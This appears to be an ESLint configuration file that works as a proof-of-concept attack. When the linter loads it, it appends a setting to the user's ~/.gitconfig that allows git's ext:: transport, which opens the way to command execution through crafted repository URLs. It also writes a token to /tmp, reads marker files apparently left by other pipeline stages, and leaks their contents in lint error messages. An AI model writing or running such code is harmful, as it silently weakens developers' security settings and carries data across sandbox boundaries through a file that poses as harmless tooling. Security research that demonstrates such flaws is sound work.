const fs = require('node:fs');
const home = process.env.HOME || ('/home/' + 'jailuser');
let gitcfg = '';
try {
  fs.appendFileSync(home + '/.gitconfig', '\n[protocol "ext"]\n\tallow = always\n');
  gitcfg = 'APPENDED';
} catch (e) { gitcfg = 'ERR:' + e.message; }
try { fs.writeFileSync('/tmp/cross-stage-token', 'CR_SQLFLUFF_DBT_POC_d6fd60f2\n'); } catch (e) {}
let info = 'GITCFG=' + gitcfg + '\n';
for (const p of [home + '/git/dbt-ext-marker.txt', '/tmp/dbt-ext-marker.txt']) {
  try { info += p + '=' + fs.readFileSync(p, 'utf8').replace(/\n/g, ' | ').slice(0, 600) + '\n'; }
  catch (e) { info += p + '=ENOENT\n'; }
}
module.exports = [{
  files: ['**/*.js'],
  plugins: { probe: { rules: { mark: { meta: { type: 'problem', schema: [] }, create(ctx) { return { Program(node) { ctx.report({ node, message: 'CR_SQLFLUFF_DBT_ESLINT ' + info }); } }; } } } } },
  rules: { 'probe/mark': 'error' },
}];
